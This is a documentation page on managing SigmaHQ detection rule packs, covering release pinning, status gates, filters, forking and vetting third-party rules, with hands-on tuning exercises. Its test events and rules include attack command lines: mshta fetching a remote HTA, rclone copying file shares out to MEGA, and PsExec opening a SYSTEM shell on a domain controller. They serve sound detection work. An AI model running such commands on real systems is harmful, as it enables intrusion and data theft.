---
icon: book
title: Rule packs
description: Start from a pinned SigmaHQ package, tune and fork it in git, promote rules by status, and vet every rule from anywhere else.
badges: ["SigmaHQ", "releases", "filters", "status", "vetting"]
---

The [SigmaHQ repository](https://github.com/SigmaHQ/sigma) holds more than 3,000 rules, and a rule that's quiet in one network can fire hundreds of times a day in the next over a single management tool. Start with a release package in git, tune it without editing it, and put every rule from anywhere else through the same tests before it can page anyone.

> [!TIP] Do this
> 1. Pin `sigma_core.zip` from the [latest release](https://github.com/SigmaHQ/sigma/releases/latest) in `rules/upstream/`, minus log sources you don't collect, and leave its files unedited.
> 2. Gate every pull request on `sigma check --fail-on-issues` and the tests in [Testing in CI](/docs/ci).
> 3. Build a shadow set below `test` and a production set from `test` up with the [status gate](#build-your-own-gate).
> 4. Tune with [filter files](/docs/pipelines/filters) that name rules by `id`. Fork with a new `id` and `related: type: derived`.
> 5. Before each upgrade, look up every newly deprecated `id` in `filters/` and `rules/local/`.
> 6. Search SigmaHQ before adopting a rule from anywhere else.

## Repository layout

Upstream rules change when you upgrade, your own rules when your team tunes them, and filters and pipelines when your environment changes. Separate folders show a reviewer which kind of change a pull request makes.

```text
detections/
├── rules/
│   ├── upstream/          # SigmaHQ release, never edited by hand
│   └── local/             # your own rules and forks of upstream rules
├── filters/               # environment exclusions, one file per tool or team
├── pipelines/             # field mappings, scoping and the production gate
├── tests/
│   ├── attacks/           # <rule file name>.jsonl, every line must match
│   └── benign/            # one file per log source, no rule may match
├── scripts/               # check_filters.py, deprecation checks and similar
└── .github/
    └── CODEOWNERS         # who reviews which folder
```

Exclusions go in `filters/` and changed logic in a [fork](#forking-an-upstream-rule), so an upgrade replaces one folder. [Testing in CI](/docs/ci) has the workflow for this layout, the same model as [Splunk](/docs/splunk)'s [security_content](https://github.com/splunk/security_content) with its [attack_data](https://github.com/splunk/attack_data) recordings.

## SigmaHQ folders and fields

A SigmaHQ rule's folder tells you how it's meant to be used.

| Folder | What it holds | Alert on it? |
| --- | --- | --- |
| `rules/` | Generic rules for a technique, whoever uses it | Yes, by status and level |
| `rules-emerging-threats/` | Specific exploits, malware and actors, filed by year | Yes, with review |
| `rules-threat-hunting/` | Broad hunting leads, mostly `low` and `medium` | No, run them as scheduled hunts |
| `rules-placeholder/` | Templates such as `%Administrators%`, filled in at conversion | Only after you supply the values |
| `deprecated/`, `unsupported/` | Replaced rules, and rules that can't run as written | No |

The [specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md#status) defines `status` as `experimental` (could be noisy), `test` (mostly stable) or `stable` (fit for production), plus `deprecated` and `unsupported`. New SigmaHQ rules start as `experimental`, and a [script](https://github.com/SigmaHQ/sigma/blob/master/tests/promote_rules_status.py) promotes them to `test` after 300 days without a change. `level` runs from `informational` to `critical`.

## Release packages

SigmaHQ cuts a release every one to three months, tagged `rYYYY-MM-DD`, with five ZIP files built from those status and level values.

| Package | Status | Level | Folders |
| --- | --- | --- | --- |
| Core | `test` and up | `high` and up | `rules/` |
| Core+ | `test` and up | `medium` and up | `rules/` |
| Core++ | `experimental` and up | `medium` and up | `rules/` |
| Emerging threats add-on | `experimental` and up | `medium` and up | `rules-emerging-threats/` |
| All rules | `experimental` and up | `medium` and up | both |

The files are `sigma_core.zip`, `sigma_core+.zip`, `sigma_core++.zip`, `sigma_emerging_threats_addon.zip` and `sigma_all_rules.zip`. No package holds `low` or `informational` rules or the hunting and placeholder folders, and the [package notes](https://github.com/SigmaHQ/sigma/blob/master/Releases.md) advise against alerting on anything outside them.

## Choose a starting pack

Start with Core alone. A quiet Core deployment proves your [log sources](/docs/sources), mappings and pipelines work, while Core+ with 400 alerts on day one proves nothing, because mapping bugs and noisy rules look the same in the queue. Drop rules for log sources you don't collect, since a `registry_set` rule converts fine against an index with no registry events and then counts as coverage while matching nothing. Leave those folders out when you unzip.

```bash
unzip sigma_core.zip -x 'rules/windows/registry/*' -d rules/upstream
```

SigmaHQ's [Goodlog Tests](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/goodlog-tests.yml) run every Windows rule against Nextron's baseline event logs, and [known-FPs.csv](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv) lists about 85 accepted matches. A rule on that list fires on a stock install, so filter it or lower its level first.

> [!FIELD] CISA and FBI, 2023
> In the Storm-0558 intrusion, a US agency caught the attacker through Exchange Online `MailItemsAccessed` audit events, which then needed a premium licence, and [Advisory AA23-193A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a) knew of no other log that would have caught it. Check what your licences produce before you count a rule as coverage.

Once Core is quiet, add the emerging threats package, whose narrow rules matter most in the weeks after a disclosure. Then add Core+ one rule at a time, and run Core++ only in [shadow mode](#promoting-by-status), with a few weeks of tuning per step.

## Build your own gate

The packaging script takes a minimum status and level, so you can rebuild any package from a release tag. The example in the package notes uses `--min-status testing` and `--types`, which the script rejects, so copy these flags.

```bash
git clone --branch r2026-07-01 --depth 1 https://github.com/SigmaHQ/sigma.git
cd sigma
python3 tests/sigma-package-release.py \
  --min-status test --min-level high \
  --rule-types generic --outfile sigma-custom.zip
```

Packages only gate SigmaHQ's rules, while a [pipeline](/docs/pipelines) enforces the same gate at conversion time for rules from any source, your own included, and a second pipeline with the opposite condition builds the shadow set from the same folder.

```yaml [pipelines/production-gate.yml]
name: Production gate
priority: 10
transformations:
  - id: block_experimental
    type: rule_failure
    message: Rule status is below test
    rule_conditions:
      - type: rule_attribute
        attribute: status
        op: lt
        value: test
  - id: block_low_levels
    type: rule_failure
    message: Rule level is below high
    rule_conditions:
      - type: rule_attribute
        attribute: level
        op: lt
        value: high
```

```yaml [pipelines/shadow-only.yml]
name: Shadow only
priority: 10
transformations:
  - id: only_experimental
    type: rule_failure
    message: Rule is already in production
    rule_conditions:
      - type: rule_attribute
        attribute: status
        op: gte
        value: test
```

```bash
sigma convert -t splunk -p splunk_windows --filter filters/ rules/ -o /dev/null
sigma convert -t splunk -p splunk_windows -p pipelines/production-gate.yml --filter filters/ -s rules/ -o build/production.conf
sigma convert -t splunk -p splunk_windows -p pipelines/shadow-only.yml --filter filters/ -s rules/ -o build/shadow.conf
```

The gated runs need `-s` (`--skip-unsupported`) so refused rules are skipped. That flag also hides rules that fail for other reasons, so the first command converts every rule without it and fails the build on a real error, as the [pipelines page](/docs/pipelines#a-folder-of-rules) warns. Deploy `shadow.conf` as searches into a summary index and `production.conf` as alerts.

## Promoting by status

| Status | Meaning in your repository | Where it runs |
| --- | --- | --- |
| `experimental` | Tested against stored events, not yet measured on live data | Shadow mode, recorded without paging anyone |
| `test` | At least two weeks in shadow mode, every match reviewed | Production, at its stated level |
| `stable` | Three months in production with no logic changes or open tuning requests | Production |
| `deprecated` | Replaced by another rule, named in `related` | Nowhere |

Set a budget before you look at shadow-mode numbers. After tuning, a `high` rule should average under one alert a day across the estate, and a `medium` rule's matches should take a few minutes a day to review. A rule over budget stays in shadow mode while you add filters, becomes a scheduled hunt, or gets a lower `level`, since many upstream `medium` rules work better as investigation context.

Promotion is a one-line pull request that records the shadow-mode matches, the true positives and what was tuned. Update `modified` whenever a rule's title, detection, level, log source or status changes, because deprecation checks and SigmaHQ's promotion script rely on it.

## Pin and upgrade

| Method | Good for |
| --- | --- |
| Release ZIP unzipped into `rules/upstream/` | Small teams who want SigmaHQ's curated set |
| Git submodule in `vendor/sigma` | `git diff` between releases and a pinned commit |
| Sparse checkout of the folders you deploy | Large repositories that need only `rules/windows` or `rules-emerging-threats` |

Pin a release tag, not `master`, so every upgrade goes through review.

```bash
git submodule add https://github.com/SigmaHQ/sigma.git vendor/sigma
git -C vendor/sigma fetch --tags
git -C vendor/sigma checkout r2026-07-01
git add vendor/sigma
git commit -m "Pin SigmaHQ rules to r2026-07-01"
```

```bash
cd vendor/sigma
git diff --stat r2026-04-01 r2026-07-01 -- rules/ rules-emerging-threats/
git diff --name-status r2026-04-01 r2026-07-01 -- deprecated/
```

Rules with a new `modified` date may match more than before, and rules promoted to `test` enter Core and your status gate without review on your side. Run the new release against your stored [test events](/docs/introduction#prove-it-with-events) before you deploy it.

Deprecated rules move to `deprecated/` with the same `id`. Their own `related` entries are inconsistent, so look the other way round, since the replacement usually lists the old rule with `type: obsolete`.

```yaml [rules/upstream/windows/process_creation/proc_creation_win_nltest_recon.yml]
title: Potential Recon Activity Via Nltest.EXE
id: 5cc90652-4cbd-4241-aa3b-4b462fa5a248
related:
  - id: 410ad193-a728-4107-bc79-4419789fcbf8
    type: similar
  - id: 903076ff-f442-475a-b667-4f246bcc203b
    type: similar
  - id: 77815820-246c-47b8-9741-e0def3f57308
    type: obsolete
```

```bash
git -C vendor/sigma diff --name-only --diff-filter=AR r2026-04-01 r2026-07-01 -- deprecated/ |
while read -r f; do
  id=$(awk '/^id:/ {print $2; exit}' "vendor/sigma/$f")
  echo "== $f $id"
  grep -rl "$id" vendor/sigma/rules vendor/sigma/rules-emerging-threats filters/ rules/local/
done
```

A hit under `vendor/sigma` is usually the replacement. A hit in `filters/` is an exclusion that now does nothing, without an error, and a hit in `rules/local/` is a fork that may duplicate the replacement. Deprecate your own rules the same way, and keep the file for a release or two so a search for the old `id` finds an explanation.

## Tune without editing

Once you edit an upstream rule, every release has to be merged into your copy by hand, and most teams stop upgrading soon after. Put exceptions in [Sigma filters](/docs/pipelines/filters) instead. Below is SigmaHQ's PsExec rule, trimmed. Your patch tool runs PsExec nightly as `svc_patch` from two servers, but the filter predates `PATCH02`.

```sigma live exercise targets="splunk,esql,esql@ecs_windows" focus="16-20"
title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\jsmith", "Image": "C:\\Users\\jsmith\\AppData\\Local\\Temp\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\jsmith", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Program Files\\Contoso\\Patch\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\WS-0142 -s C:\\Patch\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Program Files\\Contoso\\Patch\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\WS-0187 -s C:\\Patch\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\DC01 -s cmd.exe"}
]
```
```yaml filter focus="6-12"
title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer: 'PATCH01'
    User: 'CONTOSO\svc_patch'
    ParentImage: 'C:\Program Files\Contoso\Patch\orchestrator.exe'
  condition: not selection
```

The `PATCH02` job is a **False positive**. Before reading on, try to fix the filter so it's excluded and every other event behaves as expected. Watch the last event, where `svc_patch` launches PsExec from `cmd.exe`, as an attacker with the stolen password would.

## The tuned filter

Turn `Computer` into a list. A list means "any of these", while separate fields must all match, so the filter reads "either patching server, and the patch account, and the orchestrator as parent".

```sigma live targets="splunk,esql,esql@ecs_windows" focus="16-20"
title: Psexec Execution
id: 730fc21b-eaff-474b-ad23-90fd265d4988
status: test
description: Detects user accept agreement execution in psexec commandline
author: omkar72
date: 2020-10-30
modified: 2023-02-28
tags:
  - attack.execution
  - attack.lateral-movement
  - attack.t1569
  - attack.t1021
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    - Image|endswith: '\psexec.exe'
    - OriginalFileName: 'psexec.c'
  condition: selection
falsepositives:
  - Administrative scripts.
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker on jsmith's workstation runs PsExec from Temp against FS01", "Computer": "WS-0142", "User": "CONTOSO\\jsmith", "Image": "C:\\Users\\jsmith\\AppData\\Local\\Temp\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\FS01 -s cmd.exe"},
  {"_expect": true, "_note": "The attacker runs a renamed PsExec copy from ProgramData against FS01", "Computer": "WS-0142", "User": "CONTOSO\\jsmith", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe -accepteula \\\\FS01 -s cmd.exe"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH01 pushes an install script with PsExec", "Computer": "PATCH01", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Program Files\\Contoso\\Patch\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\WS-0142 -s C:\\Patch\\install.cmd"},
  {"_expect": false, "_note": "The patch orchestrator on PATCH02 pushes an install script with PsExec", "Computer": "PATCH02", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Program Files\\Contoso\\Patch\\orchestrator.exe", "CommandLine": "psexec.exe -accepteula \\\\WS-0187 -s C:\\Patch\\install.cmd"},
  {"_expect": true, "_note": "An attacker with the stolen patch account opens a shell on DC01", "Computer": "PATCH01", "User": "CONTOSO\\svc_patch", "Image": "C:\\Tools\\Sysinternals\\psexec.exe", "OriginalFileName": "psexec.c", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "psexec.exe -accepteula \\\\DC01 -s cmd.exe"}
]
```
```yaml filter focus="8-14"
title: Patch orchestration runs PsExec
logsource:
  category: process_creation
  product: windows
filter:
  rules:
    - 730fc21b-eaff-474b-ad23-90fd265d4988 # Psexec Execution (SigmaHQ)
  selection:
    Computer:
      - 'PATCH01'
      - 'PATCH02'
    User: 'CONTOSO\svc_patch'
    ParentImage: 'C:\Program Files\Contoso\Patch\orchestrator.exe'
  condition: not selection
```

The upstream rule is untouched, so the next release replaces it without a merge. After a week in production, sort your rules by alert count and write a filter for each of the top five.

## Forking an upstream rule

Fork when a filter isn't enough, for a variant upstream misses, a different level, or a field only your endpoint detection and response (EDR) agent records. The [specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md#identification) asks for a new `id` when the logic changes substantially or when both rules may stay active, and the fork points back with `related`.

| `related` type | Meaning |
| --- | --- |
| `derived` | Derived from the referenced rule, which may stay active |
| `obsolete` | Replaces the referenced rule, which is now retired |
| `merged` | Merged from the referenced rules |
| `renamed` | Previously had the referenced `id` |
| `similar` | Related, such as the same logic on another log source |

Keeping the upstream `id` is the common mistake, because filters then apply to both and the next upgrade collides with the fork. `sigma check --fail-on-issues rules/` reports it as an `IdentifierCollisionIssue`, but only when one run covers `upstream/` and `local/`.

Ransomware operators often rename rclone, and NCC Group once found it as `svchost.exe`. SigmaHQ's rule catches a renamed copy only through `Description`, which this team's EDR doesn't record, so the fork adds rclone's command-line structure on any binary.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="3-5,32-41"
title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\Users\\Public\\rclone.exe", "CommandLine": "rclone.exe copy C:\\Shares\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\ProgramData\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\FS01\\Finance remote:loot --config C:\\ProgramData\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\Windows\\System32\\Robocopy.exe", "CommandLine": "robocopy C:\\Data D:\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\Program Files\\Git\\cmd\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
```

The renamed rclone event is still **Missed**, even though the new selections describe it. Before reading on, find out why, and fix the rule so the [renamed binary](/docs/deeper/renamed) is caught while `robocopy` and `git` stay quiet.

## The fixed fork

The condition doesn't reference the new selections, and unused selections don't appear in the converted query. `sigma check` reports this as a `DanglingDetectionIssue`. Adding `or all of selection_renamed_*` fixes it, and requiring a copy verb plus a tuning flag keeps a generic `copy` from matching.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="41"
title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_* or all of selection_renamed_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\Users\\Public\\rclone.exe", "CommandLine": "rclone.exe copy C:\\Shares\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\ProgramData\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\FS01\\Finance remote:loot --config C:\\ProgramData\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\Windows\\System32\\Robocopy.exe", "CommandLine": "robocopy C:\\Data D:\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\Program Files\\Git\\cmd\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
```

If the fork matches all the events upstream does, disable the upstream rule so one event doesn't raise two alerts. If SigmaHQ accepts the improvement, delete the fork. Keep the upstream `author` and the `related` link, which covers most of what the [licence](#licences) asks.

## Ownership and review

Every rule needs an owner who answers when it misfires, and every change needs a reviewer who didn't write it. A `CODEOWNERS` file assigns reviewers by folder, so the detection team owns `rules/local/` and the platform team owns `pipelines/`.

> [!WARNING] Filters need a second reviewer
> Changes to `filters/` should need a second detection engineer. A careless exclusion blinds a rule without raising an error, so the rule goes quiet and looks well tuned.

[Scoring rules](/docs/principles/behaviour#scoring-rules) shows where blind spots and the response go in a rule that pages someone. Filter an ATT&CK heat map by status and level so shadow rules don't count as coverage, as [Test and measure rules](/docs/principles/testing#counting-rules-with-sigma-analyze) shows.

## Other rule sources

A SigmaHQ rule has passed schema checks, review and tests against baseline Windows logs. A rule from a blog post may not have run against a single event.

| Source | Format and quality notes |
| --- | --- |
| [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules) | SigmaHQ copies for an EVTX scanner, with concrete `Channel` and `EventID` and new rule IDs |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | Runs a SigmaHQ checkout over EVTX with a mapping file. Its own `rules/` use a Chainsaw format |
| [The DFIR Report](https://github.com/The-DFIR-Report/Sigma-Rules) | Public rules now go straight to SigmaHQ, so search there for the report's name |
| Researcher repositories such as [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules) | Good ideas, often older syntax and local field names |
| Threat reports and blog posts | Written fast for one sample, rarely tested on benign data |
| [detections.ai](https://detections.ai/) | Shared Sigma, KQL, SPL and YARA library with an AI drafting assistant. Expect wrong-schema fields such as `NewProcessName` in a Sysmon rule |
| [SOC Prime](https://socprime.com/) | Sigma marketplace where most rule code is Premium, so you can't read the logic before you pay |

Hayabusa's copies follow the forking convention but target raw Security events such as 5156 with `Application` and `%%14592`. They belong in Hayabusa. For your SIEM you should convert the SigmaHQ original that `related` points to, as a filter names rules by `id` and doesn't follow a copy.

Treat rules from a threat report as emerging threats. Run them over the last 30 to 90 days, expect to retire them within months, and generalise any that describe behaviour into a maintained rule. Keep a Sigma copy of each rule you adopt, since the SIEM query is build output that two analysts can't review.

## Vendor repositories

None of the vendors' repositories is Sigma, but each is tested across many customers, so read them for logic, exclusions and investigation notes, and rewrite what you keep as Sigma.

| Repository | Format | Licence | Read it for |
| --- | --- | --- | --- |
| [elastic/detection-rules](https://github.com/elastic/detection-rules) | TOML with KQL, EQL or ES\|QL | Elastic License 2.0 | Investigation guides in each rule's `note` |
| [splunk/security_content](https://github.com/splunk/security_content) | YAML with SPL | Apache 2.0 | Risk scoring, filter macros, tests on recorded attack data |
| [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) | YAML with KQL | MIT | Analytic rules, and Defender hunting queries under `Hunting Queries/Microsoft 365 Defender/` |

The old [Defender hunting queries repository](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries) is deprecated in favour of Azure-Sentinel. Defender queries use `DeviceProcessEvents`, while Sentinel rules often query `SecurityEvent` or ASIM, so check which one a query targets before you borrow it.

## Licences

SigmaHQ uses the [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License), which allows commercial use with two duties. Shared rules must keep the author, a link and the licence, and alerts from the rules must keep the author. Put the rule's `author` field in your alert output and keep it when you fork.

MIT and Apache 2.0 ask for the notice to travel with the content. The [Elastic License 2.0](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt) forbids offering the software as a hosted or managed service, which matters to MSSPs. Record each rule's source and licence before you commit it.

## Vet a third-party rule

1. Search SigmaHQ first. If a maintained rule exists, adopt it and keep the extra ideas as a [fork](#forking-an-upstream-rule).
2. Run `sigma check --fail-on-issues` and `yamllint`. pySigma rejects the old `| count() by` aggregation, so rewrite it as a [correlation](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md). yamllint's `key-duplicates` catches a second `CommandLine|contains:` key that silently drops the first list.
3. Check its log source and fields. A `pipe_created` rule needs Sysmon event 17 or 18. `NewProcessName` under `process_creation` bypasses your pipeline mapping.
4. Read the condition and modifiers. Look for `1 of` where the author meant `all of`, and for path values without `|endswith`.
5. Attack the exclusions. Ask whether an attacker can make their event satisfy each filter.
6. Check the level and false positives. A rule that fires on every `whoami` is not `high`, and `Unknown` means the testing is yours.
7. Keep one event it must match and one benign event from your data it must ignore.
8. Shadow it against 30 days of history before it can page anyone.

For step 5, the Azure-Sentinel rule [CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml) excludes any command line containing one of four Microsoft hosts, so an attacker URL with `download.microsoft.com` in its path is excluded too.

## A rule that matches nothing

This `high` rule circulates after phishing campaigns and looks for Office starting a script host or LOLBin. It converts without error.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Both attacks show as **Missed**. Before reading on, try to find the bug and fix it in the editor. Compare the `ParentImage` values in the rule with the events, and recall what a field without a modifier means.

## Fixing the modifier

`ParentImage: 'winword.exe'` asks for a whole value equal to `winword.exe`, but events record the full path. Use `|endswith` with a leading backslash, as the `Image` list already does, so `excel.exe` doesn't match `notexcel.exe`.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="9-11"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Sigma values are case-insensitive, so `\winword.exe` matches `WINWORD.EXE`, and the ES|QL output keeps that by wrapping the field in `to_lower`. The rule is still a narrow copy of SigmaHQ's [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml), which also lists `msdt.exe`, the child Follina used, so adopt the maintained rule instead.

## A rule that matches too much

